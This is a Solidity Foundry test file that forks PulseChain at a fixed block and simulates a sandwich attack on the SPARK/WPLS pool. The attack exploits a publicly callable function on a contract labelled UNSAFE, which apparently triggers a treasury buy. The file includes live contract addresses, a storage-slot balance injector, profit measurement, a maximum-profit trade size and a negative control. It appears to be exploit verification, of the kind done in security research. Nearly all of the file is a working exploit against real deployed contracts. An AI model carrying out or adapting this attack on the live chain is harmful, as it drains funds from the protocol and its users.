// SPDX-License-Identifier: MIT
pragma solidity 0.8.24;

interface Vm {
    function createSelectFork(string calldata, uint256) external returns (uint256);
    function prank(address) external;
    function startPrank(address, address) external;
    function stopPrank() external;
    function warp(uint256) external;
    function load(address, bytes32) external view returns (bytes32);
    function store(address, bytes32, bytes32) external;
}
interface IERC20 {
    function balanceOf(address) external view returns (uint256);
    function approve(address, uint256) external returns (bool);
    function transfer(address, uint256) external returns (bool);
}
interface IRouter {
    function swapExactTokensForTokensSupportingFeeOnTransferTokens(uint256,uint256,address[] calldata,address,uint256) external;
}
contract Ex27Live {
    Vm constant vm = Vm(address(uint160(uint256(keccak256("hevm cheat code")))));
    address constant MC = 0x63c2a0083861F8C496A0A29BD8BA223E1180664e;
    address constant SPARK = 0x6386704cD6f7A584EA9D23cccA66aF7EBA5a727e;
    address constant WPLS = 0xA1077a294dDE1B09bB078844df40758a5D0f9a27;
    address constant ROUTER = 0x76C08825b4A675FD6a17A244660BabeB4ADA79d5;
    address constant UNSAFE = 0x99Af6805aE3facA9aEc1987b4ba75868291D0Dcf;
    address constant TREASURY = 0x3CD924A1b850ecdB093D77B682150E29bE75C21e;
    address constant ATTACKER = address(0xA11CE);
    event log_named_uint(string key, uint256 val);

    function setUp() public { vm.createSelectFork("https://rpc.pulsechain.com", 28367912); }

    function _sandwich(uint256 A) internal returns (uint256 profit, uint256 treasuryGain, uint256 wplsOut) {
        _giveToken(SPARK, MC, ATTACKER, A);
        uint256 tb = IERC20(WPLS).balanceOf(TREASURY);
        vm.startPrank(ATTACKER, ATTACKER);
        IERC20(SPARK).approve(ROUTER, type(uint256).max);
        IERC20(WPLS).approve(ROUTER, type(uint256).max);
        address[] memory sellPath = new address[](2); sellPath[0]=SPARK; sellPath[1]=WPLS;
        IRouter(ROUTER).swapExactTokensForTokensSupportingFeeOnTransferTokens(A,0,sellPath,ATTACKER,block.timestamp);
        wplsOut = IERC20(WPLS).balanceOf(ATTACKER);
        (bool ok, bytes memory ret) = UNSAFE.call(abi.encodeWithSelector(0xe1423962));
        if (!ok) { assembly { revert(add(ret,32), mload(ret)) } }
        address[] memory buyPath = new address[](2); buyPath[0]=WPLS; buyPath[1]=SPARK;
        IRouter(ROUTER).swapExactTokensForTokensSupportingFeeOnTransferTokens(wplsOut,0,buyPath,ATTACKER,block.timestamp);
        vm.stopPrank();
        uint256 finalSpark = IERC20(SPARK).balanceOf(ATTACKER);
        profit = finalSpark > A ? finalSpark - A : 0;
        treasuryGain = IERC20(WPLS).balanceOf(TREASURY) - tb;
    }


    function _giveToken(address token, address refHolder, address to, uint256 amount) internal {
        uint256 bal = IERC20(token).balanceOf(refHolder);
        require(bal > 0, "ref bal zero");
        for (uint256 s = 0; s < 50; s++) {
            bytes32 slot = keccak256(abi.encode(refHolder, s));
            if (uint256(vm.load(token, slot)) == bal) {
                vm.store(token, keccak256(abi.encode(to, s)), bytes32(amount));
                return;
            }
        }
        revert("slot not found");
    }
    function test_live_dossier_sandwich() public {
        uint256 A = 2_020_758_848_898_013_800_000_000;
        (uint256 profit, uint256 tg, uint256 w) = _sandwich(A);
        emit log_named_uint("A", A);
        emit log_named_uint("wplsOut", w);
        emit log_named_uint("profitSpark", profit);
        emit log_named_uint("treasuryWPLS", tg);
        require(profit > 0, "not profitable");
    }
    function test_live_max_profit_36M() public {
        uint256 A = 36065269428826253442966831;
        (uint256 profit,,) = _sandwich(A);
        emit log_named_uint("A_max", A);
        emit log_named_uint("profitSpark_max", profit);
        require(profit > 0, "not profitable");
    }
    function test_live_full_cycle_acquire_from_pool() public {
        // Start with 17,525,058.523640038964694361 WPLS, buy A SPARK from pool, sandwich, sell all SPARK back
        uint256 W0 = 17_525_058_523_640_038_964_694_361;
        vm.prank(0xE56043671df55dE5CDf8459710433C10324DE0aE);
        IERC20(WPLS).transfer(ATTACKER, W0);
        vm.startPrank(ATTACKER, ATTACKER);
        IERC20(SPARK).approve(ROUTER, type(uint256).max);
        IERC20(WPLS).approve(ROUTER, type(uint256).max);
        address[] memory buyPath = new address[](2); buyPath[0]=WPLS; buyPath[1]=SPARK;
        IRouter(ROUTER).swapExactTokensForTokensSupportingFeeOnTransferTokens(W0,0,buyPath,ATTACKER,block.timestamp);
        uint256 A = IERC20(SPARK).balanceOf(ATTACKER);
        address[] memory sellPath = new address[](2); sellPath[0]=SPARK; sellPath[1]=WPLS;
        IRouter(ROUTER).swapExactTokensForTokensSupportingFeeOnTransferTokens(A,0,sellPath,ATTACKER,block.timestamp);
        uint256 w = IERC20(WPLS).balanceOf(ATTACKER);
        (bool ok, bytes memory ret) = UNSAFE.call(abi.encodeWithSelector(0xe1423962));
        if (!ok) { assembly { revert(add(ret,32), mload(ret)) } }
        IRouter(ROUTER).swapExactTokensForTokensSupportingFeeOnTransferTokens(w,0,buyPath,ATTACKER,block.timestamp);
        uint256 s = IERC20(SPARK).balanceOf(ATTACKER);
        IRouter(ROUTER).swapExactTokensForTokensSupportingFeeOnTransferTokens(s,0,sellPath,ATTACKER,block.timestamp);
        vm.stopPrank();
        uint256 finalW = IERC20(WPLS).balanceOf(ATTACKER);
        emit log_named_uint("W0", W0);
        emit log_named_uint("finalWPLS", finalW);
        emit log_named_uint("pnlWPLS_signed", finalW > W0 ? finalW - W0 : 0);
        require(finalW < W0, "unexpected profit");
    }
    function test_trigger_only_negative_control() public {
        uint256 tb = IERC20(WPLS).balanceOf(TREASURY);
        vm.prank(address(0xBEEF));
        (bool ok, bytes memory ret) = UNSAFE.call(abi.encodeWithSelector(0xe1423962));
        require(ok, string(ret));
        emit log_named_uint("treasuryGain_noSandwich", IERC20(WPLS).balanceOf(TREASURY)-tb);
    }
}
